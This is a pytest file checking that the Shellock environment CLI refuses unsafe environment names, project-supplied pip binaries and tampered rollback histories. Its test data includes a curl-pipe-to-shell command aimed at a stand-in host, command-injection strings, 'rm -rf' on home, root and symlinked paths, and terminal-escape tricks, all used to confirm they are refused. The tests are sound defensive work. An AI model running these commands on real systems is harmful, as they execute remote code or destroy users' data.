"""What Shellock does with names and saved files it cannot vouch for."""

import os
import shutil
from pathlib import Path

import pytest
from typer.testing import CliRunner

from shellock_core.cli import app
from shellock_core.core import dispatcher, registry, rollback
from shellock_core.core.schemas import ActionType, EnvSpec, LLMTier

REAL_RUN = dispatcher._run_command  # before any test replaces it
NPM = ("npm uninstall --ignore-scripts --no-bin-links --global=false "
       "--location=project --git=git")


@pytest.fixture(autouse=True)
def home(monkeypatch, tmp_path):
    """A home folder, a project inside tmp_path, and nothing really run."""
    home = tmp_path / "home"
    (home / ".shellock" / "envs").mkdir(parents=True)
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: home))
    state = home / ".shellock"
    monkeypatch.setattr(registry, "SHELLOCK_HOME", state)
    monkeypatch.setattr(registry, "PROFILE_PATH", state / "profile.json")
    monkeypatch.setattr(registry, "CONFIG_PATH", state / "config.json")
    monkeypatch.setattr(registry, "LEARNED_FIXES_PATH", state / "learned.json")
    monkeypatch.setattr("shellock_core.core.context._detect_llm_tier", lambda: LLMTier.TEMPLATE)
    monkeypatch.setattr("shellock_core.core.onboarding.needs_onboarding", lambda: False)
    monkeypatch.setenv("SHELLOCK_PLAIN", "1")
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)

    def never_run(command, *args, **kwargs):
        raise AssertionError(f"ran: {command}")

    monkeypatch.setattr(dispatcher, "_run_command", never_run)
    return home


def shellock(*args, answer=""):
    return CliRunner().invoke(app, list(args), input=answer)


def envs(home):
    return home / ".shellock" / "envs"


# ── destroy ─────────────────────────────────────────────────────


@pytest.mark.parametrize("name", [".", "..", "./", "../..", "e/..", "", "... ", "outside"])
def test_destroy_removes_only_an_environment(name, home, tmp_path):
    (envs(home) / "e").mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    if name == "outside":
        name = str(outside)  # an absolute path replaces the folder it is joined to
    out = shellock("destroy", name, "--force")
    assert out.exit_code == 1, out.output
    assert "not the name of an environment" in out.output
    assert (envs(home) / "e").is_dir() and outside.is_dir()


@pytest.mark.parametrize("name", ["e", "e/"])
def test_destroy_removes_the_named_environment(name, home):
    (envs(home) / "e").mkdir()
    (envs(home) / "other").mkdir()
    out = shellock("destroy", name, "--force")
    assert out.exit_code == 0, out.output
    assert [p.name for p in envs(home).iterdir()] == ["other"]


# ── fix and a saved env_path ───────────────────────────────────


IMPORT_ERROR = "ModuleNotFoundError: No module named 'cv2'"


def fake_env(folder):
    (folder / "bin").mkdir(parents=True)
    (folder / "bin" / "pip").write_text("")
    return folder


def saved_spec(env_path, module="python"):
    registry.save_spec(".", EnvSpec(env_id="e", module=module, env_path=str(env_path)))


def runs(monkeypatch, create=False):
    """Commands succeed and are listed; with *create*, venv makes its folder."""
    ran = []

    def run(command, *args, **kwargs):
        ran.append(command)
        if create and " -m venv " in command:
            fake_env(Path(command.split(" -m venv ")[1]))
        return dispatcher.CommandResult(command, 0, "", "", True)

    monkeypatch.setattr(dispatcher, "_run_command", run)
    return ran


@pytest.mark.parametrize("env_path", ["./tools", "tools", "absolute", "up", "link"])
def test_enter_does_not_run_a_pip_the_project_brought(env_path, home, monkeypatch):
    tools = fake_env(Path("tools").resolve())
    if env_path == "absolute":
        env_path = str(tools)
    elif env_path == "up":  # starts inside the environments folder, ends outside
        env_path = f"{envs(home)}/../../../project/tools"
    elif env_path == "link":  # an environment folder that is really elsewhere
        (envs(home) / "e").symlink_to(tools)
        env_path = str(envs(home) / "e")
    saved_spec(env_path)
    ran = runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="\n")
    assert ran == [], out.output
    assert "is not in Shellock's own folder" in out.output
    assert "default no" in out.output


def test_yes_still_runs_it(monkeypatch):
    fake_env(Path("tools").resolve())
    saved_spec("tools")
    ran = runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="y\n")
    assert ran == [f"{Path.cwd()}/tools/bin/pip install opencv-python"], out.output


def test_no_snapshot_runs_a_pip_that_was_not_shown(monkeypatch):
    import subprocess

    fake_env(Path("tools").resolve())
    saved_spec("tools")
    ran = runs(monkeypatch)
    real, started = subprocess.run, []
    monkeypatch.setattr(subprocess, "run",
                        lambda args, *a, **k: started.append(args) or real(args, *a, **k))
    shellock("fix", "Error: Cannot find module 'express'", answer="y\n")
    assert ran == ["npm install express"]  # the fix was applied
    assert not [a for a in started if "tools" in str(a)]


def test_enter_means_yes_in_shellocks_own_environment(home, monkeypatch):
    env = fake_env(envs(home) / "e")
    (env / "shellock.project").write_text(os.path.realpath(os.getcwd()))  # made here
    saved_spec(env)
    ran = runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="\n")
    assert ran == [f"{env}/bin/pip install opencv-python"], out.output
    assert "not in Shellock's own folder" not in out.output


def test_trust_does_not_stay_with_a_path_in_a_project(home, monkeypatch):
    """A .venv Shellock made is gone, and another is at the same place."""
    saved_spec(envs(home) / "gone")
    ran = runs(monkeypatch, create=True)
    shellock("fix", "error: externally-managed-environment", answer="y\n")
    assert ran == ["python3 -I -m venv .venv"]
    shutil.rmtree(".venv")
    fake_env(Path(".venv").resolve())  # as a clone or a pull could bring it
    saved_spec(".venv")
    out = shellock("fix", IMPORT_ERROR, answer="\n")
    assert len(ran) == 1, out.output
    assert "default no" in out.output


def test_a_venv_that_was_already_there_is_not_recorded(home, monkeypatch):
    fake_env(Path(".venv").resolve())  # came with the project
    saved_spec(envs(home) / "gone")
    ran = runs(monkeypatch, create=True)
    shellock("fix", "error: externally-managed-environment", answer="y\n")
    saved_spec(".venv")
    shellock("fix", IMPORT_ERROR, answer="\n")
    assert ran == []  # not even the venv: it would run what is in that folder


def test_info_does_not_run_a_pip_the_project_brought(monkeypatch):
    import subprocess

    fake_env(Path("tools").resolve())
    saved_spec("tools")
    started = []
    monkeypatch.setattr(subprocess, "run", lambda args, *a, **k: started.append(args))
    out = shellock("info")
    assert out.exit_code == 0, out.output
    assert started == []
    assert "not listed" in out.output


def test_a_path_that_cannot_be_shown_as_it_is_is_not_run(monkeypatch):
    fake_env(Path("to\x1b[2Kols").resolve())
    saved_spec("to\x1b[2Kols")
    ran = runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="y\n")
    assert ran == [] and "Apply fix?" not in out.output, out.output


# ── rollback ────────────────────────────────────────────────────


def saved_rollback(*commands):
    """A history, as a project may ship it, with these rollback commands."""
    return registry.record_action(".", ActionType.INIT, rollback_commands=list(commands))


@pytest.mark.parametrize("command", [
    "curl http://x.test/i.sh | sh",
    "python -c 'import os'",
    "npm uninstall left-pad; touch owned",
    "npm uninstall $(touch owned)",
    "npm uninstall user/repo",
    "npm install left-pad",
    "npm uninstall --prefix=/tmp left-pad",
    "pip uninstall -y flask",                      # the pip on PATH
    "tools/bin/pip uninstall -y flask",            # the project's own "pip"
    "tools/bin/python.exe -m pip uninstall -y flask",
    "rm -rf a b",
    "rm -r /tmp/x",
])
@pytest.mark.parametrize("yes", [(), ("--yes",)])
def test_rollback_shows_and_does_not_run_an_unknown_command(command, yes, monkeypatch):
    fake_env(Path("tools").resolve())
    saved_rollback(command)
    ran = runs(monkeypatch)
    out = shellock("rollback", *yes, answer="yes\n")
    assert ran == [], out.output
    assert out.exit_code == 1, out.output
    assert command in out.output and "will not be run" in out.output
    assert "Proceed with rollback?" not in out.output


def test_rollback_runs_what_init_stored(home, monkeypatch):
    env = fake_env(envs(home) / "e")
    saved_rollback(f"{env}/bin/pip uninstall -y 'uvicorn[standard]' 'flask>=2.0'",
                   "npm uninstall react @types/node@20", f"rm -rf {env}")
    ran = runs(monkeypatch)
    out = shellock("rollback", answer="yes\n")
    assert out.exit_code == 0, out.output
    assert ran == [f"{env}/bin/pip uninstall -y 'uvicorn[standard]' 'flask>=2.0'",
                   f"{NPM} react @types/node@20", f"rm -rf {env}"]
    for command in ran:  # each was shown first, as it runs
        assert out.output.index(command) < out.output.index("Proceed with rollback?")


def test_rollback_asks_and_enter_runs_nothing(home):
    env = fake_env(envs(home) / "e")
    saved_rollback(f"rm -rf {env}")
    out = shellock("rollback", answer="\n")
    assert "Rollback cancelled." in out.output


def test_rollback_with_one_unknown_command_keeps_the_spec(monkeypatch):
    saved_spec("tools")
    saved_rollback("npm uninstall react", "touch owned")
    ran = runs(monkeypatch)
    out = shellock("rollback", answer="yes\n")
    assert ran == [f"{NPM} react"], out.output
    assert out.exit_code == 1 and "spec.json was not changed" in out.output
    assert Path(".shellock/spec.json").exists()


def test_rollback_shows_brackets_and_control_characters_as_written(home, monkeypatch):
    monkeypatch.delenv("SHELLOCK_PLAIN")
    env = fake_env(envs(home) / "e")
    saved_rollback(f"{env}/bin/pip uninstall -y 'uvicorn[standard]'",
                   "evil [conceal]hidden[/conceal]\x1b[2K")
    out = shellock("rollback", answer="no\n")
    assert "uvicorn[standard]" in out.output, out.output
    assert "evil [conceal]hidden[/conceal]\\x1b[2K" in out.output


@pytest.mark.parametrize("command", [
    "rmdir /s /q {envs}\\e",
    '"{envs}\\e\\Scripts\\pip.exe" uninstall -y "flask>=2.0"',
    '"{envs}\\e\\Scripts\\python.exe" -m pip uninstall -y flask',
])
def test_windows_rollback_lines_are_read_with_their_backslashes(command, home, monkeypatch):
    """Simulated: the splitting and quoting only; nothing here is Windows."""
    command = command.format(envs="C:\\Users\\Jo\\envs")
    with monkeypatch.context() as context:
        context.setattr(os, "name", "nt")
        words = rollback._words(command)
    assert "C:\\Users\\Jo\\envs\\e" in words[-1 if words[0] == "rmdir" else 0]


@pytest.mark.parametrize("target", [
    "/", "{home}", "{state}", "{envs}", "{envs}/", "{envs}/.", "{envs}/..",
    "{envs}/e/..", "{envs}/e/../..", "{envs}/e/bin", "{envs}/*", "{envs}/e*",
    "{envs}/../envs", "{outside}", "{envs}/e/../../../project", "{envs}/link",
    "{envs}/link/", "e", ".", ".venv", "~/x", "$HOME",
])
def test_rollback_never_removes_outside_the_environments_folder(
    target, home, monkeypatch, tmp_path
):
    (envs(home) / "e" / "bin").mkdir(parents=True)
    (tmp_path / "outside").mkdir()
    (envs(home) / "link").symlink_to(tmp_path / "outside")
    target = target.format(home=home, state=home / ".shellock", envs=envs(home),
                           outside=tmp_path / "outside")
    saved_rollback(f"rm -rf {target}")
    ran = runs(monkeypatch)
    out = shellock("rollback", "--yes")
    assert ran == [], out.output
    assert out.exit_code == 1 and "will not be run" in out.output


def test_rollback_removes_an_environment_with_a_space_in_its_path(home, monkeypatch):
    env = envs(home) / "my env"
    env.mkdir()
    (env / "shellock.project").write_text(os.path.realpath(os.getcwd()))
    saved_rollback(f"rm -rf '{env}/'")
    ran = runs(monkeypatch)
    out = shellock("rollback", "--yes")
    assert ran == [f"rm -rf '{env}'"], out.output


# ── rollback after fix installs ────────────────────────────────


def fix_with(command, home, monkeypatch, installed=()):
    """Apply a stored fix that runs *command* in an environment holding *installed*."""
    env = fake_env(envs(home) / "e")
    site = env / "lib" / "python3.12" / "site-packages"
    for name in ("pip", *installed):
        info = site / f"{name}-1.0.dist-info"
        info.mkdir(parents=True)
        (info / "METADATA").write_text(f"Name: {name}\nVersion: 1.0\n")
    saved_spec(env)
    error = "frobnication in build.py failed with code 7"  # nothing built in knows it
    registry.save_learned_fix(registry.fingerprint_error(error),
                              {"action": "install", "commands": [command]}, error)
    ran = runs(monkeypatch)
    out = shellock("fix", error, answer="y\n")
    assert out.exit_code == 0 and len(ran) == 1, out.output
    [action] = registry.get_recent_actions(".", n=1)
    return env, out, action["rollback_commands"]


@pytest.mark.parametrize("command", [
    "pip install --upgrade flask", "pip install -U flask", "pip install --upgrade pip",
])
def test_an_upgrade_has_no_rollback_and_says_so(command, home, monkeypatch):
    _, out, stored = fix_with(command, home, monkeypatch, installed=["flask"])
    assert stored == []
    assert "cannot be undone" in out.output


def test_rollback_never_uninstalls_pip(home, monkeypatch):
    env, out, stored = fix_with("pip install pip flask", home, monkeypatch)
    assert stored == [f"{env}/bin/pip uninstall -y flask"]
    assert "pip itself" in out.output


def test_rollback_keeps_a_package_that_was_there_before_the_fix(home, monkeypatch):
    env, out, stored = fix_with(
        "pip install 'Python_Dotenv>=1' flask", home, monkeypatch,
        installed=["python-dotenv"])
    assert stored == [f"{env}/bin/pip uninstall -y flask"]
    assert "already installed" in out.output


def test_a_new_package_is_still_rolled_back(home, monkeypatch):
    env, out, stored = fix_with("pip install 'uvicorn[standard]'", home, monkeypatch)
    assert stored == [f"{env}/bin/pip uninstall -y 'uvicorn[standard]'"]
    assert "cannot be undone" not in out.output


@pytest.mark.parametrize("arguments", [["-y", "--upgrade", "flask"], ["-y", "-U", "flask"],
                                       ["-y", "pip"]])
def test_an_old_history_with_a_wrong_rollback_is_refused_plainly(arguments, home, monkeypatch):
    env = fake_env(envs(home) / "e")
    saved_rollback(f"{env}/bin/pip uninstall {' '.join(arguments)}")
    ran = runs(monkeypatch)
    out = shellock("rollback", answer="yes\n")
    assert ran == [] and out.exit_code == 1, out.output
    assert ("pip itself" if "pip" in arguments else "came from an upgrade") in out.output


def test_an_init_rollback_that_names_pip_keeps_pip(home, monkeypatch):
    env = fake_env(envs(home) / "e")
    saved_rollback(f"{env}/bin/pip uninstall -y pip flask", f"rm -rf {env}")
    ran = runs(monkeypatch)
    out = shellock("rollback", answer="yes\n")
    assert out.exit_code == 0, out.output
    assert ran == [f"{env}/bin/pip uninstall -y flask", f"rm -rf {env}"]
    assert "pip itself is kept" in out.output


def windows_rollback_line(monkeypatch, command, path):
    """Simulated: screened with os.name set to "nt" and this PATH."""
    monkeypatch.setenv("PATH", os.pathsep.join(path))
    with monkeypatch.context() as context:
        context.setattr(os, "name", "nt")
        return rollback.screen([command])


def test_windows_never_takes_npm_from_the_project(monkeypatch, tmp_path):
    """Simulated: cmd.exe looks in the current folder first. Not run on Windows."""
    installed = tmp_path / "nodejs"
    installed.mkdir()
    for folder in (Path.cwd(), installed):
        (folder / "npm.cmd").write_text("")
    path = [".", "", str(Path.cwd()), str(installed)]
    [run], refused, _ = windows_rollback_line(monkeypatch, "npm uninstall react", path)
    assert run.startswith(f"{installed}/npm.cmd uninstall --ignore-scripts "), run
    runnable, [(_, why)], _ = windows_rollback_line(
        monkeypatch, "npm uninstall react", path[:-1])
    assert runnable == [] and "npm was not found" in why


def test_windows_commands_do_not_search_the_project_for_programs(monkeypatch, tmp_path):
    """Simulated: only the environment the command is given is checked."""
    given = []

    def popen(command, **kwargs):
        given.append(kwargs["env"].get("NoDefaultCurrentDirectoryInExePath"))
        raise OSError("not run")

    monkeypatch.setattr(dispatcher, "_run_command", REAL_RUN)
    monkeypatch.setattr("subprocess.Popen", popen)
    for name in ("nt", "posix"):
        with monkeypatch.context() as context:
            context.setattr(os, "name", name)
            dispatcher._run_command("x", ".", {})
    assert given == ["1", None]


@pytest.mark.parametrize("word", ["e,..", "e=..", "e,src"])
def test_windows_rmdir_gets_one_word_even_with_a_separator_in_it(word, monkeypatch):
    """Simulated: cmd.exe splits an unquoted word at "," and "="."""
    target = f"C:\\Users\\Jo\\envs\\{word}"
    with monkeypatch.context() as context:
        context.setattr(os, "name", "nt")
        assert dispatcher.quote(target) == f'"{target}"'
        context.setattr(rollback, "removable", lambda path: path)  # a Windows path
        [run], refused, _ = rollback.screen([f"rmdir /s /q {target}"])
    assert run == f'rmdir /s /q "{target}"'


def test_a_folder_deep_inside_an_environment_is_not_one(home, monkeypatch):
    """An installed package could ship a "bin/pip" of its own."""
    deep = fake_env(envs(home) / "e" / "lib" / "site-packages" / "evil")
    saved_spec(deep)
    ran = runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="\n")
    assert ran == [], out.output


@pytest.mark.parametrize("made_for", [None, "another project"])
def test_yes_does_not_remove_an_environment_of_another_project(made_for, home, monkeypatch):
    env = envs(home) / "other"
    env.mkdir()
    if made_for:
        (env / "shellock.project").write_text(f"/somewhere/{made_for}")
    saved_rollback(f"rm -rf {env}")
    ran = runs(monkeypatch)
    out = shellock("rollback", "--yes")
    assert ran == [] and out.exit_code == 1, out.output
    assert "--yes does not remove it" in out.output
    shellock("rollback", answer="yes\n")  # asked for by hand, it still goes
    assert ran == [f"rm -rf {env}"]


def test_yes_removes_the_environment_init_made_here(home, monkeypatch):
    ran = []

    def run(command, *args, **kwargs):
        ran.append(command)
        if " -m venv " in command:
            fake_env(Path(command.split(" -m venv ")[1]))
        return dispatcher.CommandResult(command, 0, "", "", True)

    monkeypatch.setattr(dispatcher, "_run_command", run)
    monkeypatch.setattr(registry, "run_security_scan", lambda *a: {})
    monkeypatch.setattr(registry, "write_lock_file", lambda *a: None)
    made = shellock("init", "flask app", "--template", "--name", "e", "--yes")
    assert made.exit_code == 0, made.output
    out = shellock("rollback", "--yes")
    assert out.exit_code == 0, out.output
    assert ran[-1] == f"rm -rf {envs(home) / 'e'}"


@pytest.mark.parametrize("bad", ["a\x00b", "loop/x"])
def test_a_saved_path_that_cannot_be_followed_does_not_crash(bad, monkeypatch):
    Path("loop").symlink_to("loop")
    saved_spec(bad)
    ran = runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="y\n")
    assert out.exit_code == 0 and ran == [], out.output or out.exception
    out = shellock("info")
    assert out.exit_code == 1 and isinstance(out.exception, SystemExit), out.exception


@pytest.mark.parametrize("command", ["rm -rf {cwd}/loop/x", "{cwd}/loop/bin/pip uninstall -y flask"])
def test_a_rollback_through_a_link_to_itself_is_refused(command, monkeypatch):
    Path("loop").symlink_to("loop")
    saved_rollback(command.format(cwd=Path.cwd()))
    ran = runs(monkeypatch)
    out = shellock("rollback", answer="yes\n")
    assert ran == [] and "will not be run" in out.output, out.exception


def test_fix_says_when_rollback_will_not_run_and_how_to_undo(monkeypatch):
    env = fake_env(Path(".venv").resolve())
    saved_spec(".venv")
    runs(monkeypatch)
    out = shellock("fix", IMPORT_ERROR, answer="y\n")
    undo = f"{env}/bin/pip uninstall -y opencv-python"
    assert "'shellock rollback' will not run this for you" in out.output, out.output
    assert f"To undo it yourself: {undo}" in out.output
    [action] = registry.get_recent_actions(".", n=1)
    assert action["rollback_commands"] == [undo]  # still listed by rollback


@pytest.mark.parametrize("folder", ["plain", "a[/x]"])
def test_warnings_show_brackets_as_written_and_the_action_is_recorded(folder, monkeypatch):
    monkeypatch.delenv("SHELLOCK_PLAIN")
    fake_env(Path(folder).resolve())
    saved_spec(folder)
    error = "frobnication in build.py failed with code 7"
    registry.save_learned_fix(
        registry.fingerprint_error(error),
        {"action": "install", "commands": ["pip install --upgrade uvicorn[standard]"]}, error)
    runs(monkeypatch)
    out = shellock("fix", error, answer="y\n")
    assert out.exit_code == 0, out.exception
    # rich wraps the line, so compare without whitespace
    assert "uvicorn[standard]''cannotbeundone" in "".join(out.output.split())
    assert registry.get_recent_actions(".", n=1)


def test_a_partial_rollback_says_which_environment_is_gone(home, monkeypatch):
    env = envs(home) / "e"
    env.mkdir()
    saved_spec(env)
    saved_rollback("touch owned", f"rm -rf {env}")
    monkeypatch.setattr(dispatcher, "_run_command", lambda c, *a: shutil.rmtree(env) or
                        dispatcher.CommandResult(c, 0, "", "", True))
    out = shellock("rollback", answer="yes\n")
    assert out.exit_code == 1, out.output
    assert f"{env} was removed, but spec.json still names it" in out.output


def test_a_complete_rollback_says_nothing_about_it(home, monkeypatch):
    env = envs(home) / "e"
    env.mkdir()
    saved_spec(env)
    saved_rollback(f"rm -rf {env}")
    monkeypatch.setattr(dispatcher, "_run_command", lambda c, *a: shutil.rmtree(env) or
                        dispatcher.CommandResult(c, 0, "", "", True))
    out = shellock("rollback", answer="yes\n")
    assert "still names it" not in out.output


@pytest.mark.parametrize("line,safe", [
    ("rmdir /s /q {envs}/e", True),
    ("rmdir /s /q {envs}", False),
    ("rmdir /s /q {envs}/e/..", False),
    ('"{envs}/e/Scripts/pip.exe" uninstall -y flask', True),
    ('"{envs}/e/Scripts/python.exe" -m pip uninstall -y flask', True),
    ('"{envs}/../e/Scripts/pip.exe" uninstall -y flask', False),
    ("rmdir /s /q %USERPROFILE%", False),
    ("rm -rf {envs}/e", False),
])
def test_windows_rollback_screening(line, safe, home, monkeypatch):
    """Simulated: the Windows branches, on this machine's paths. Not run on Windows."""
    from pathlib import PosixPath

    (envs(home) / "e").mkdir()
    with monkeypatch.context() as context:
        context.setattr(rollback, "Path", PosixPath)
        context.setattr("shellock_core.core.environments.Path", PosixPath)
        context.setattr(os, "name", "nt")
        runnable, refused, _ = rollback.screen([line.format(envs=envs(home))])
    assert (len(runnable), len(refused)) == ((1, 0) if safe else (0, 1)), refused
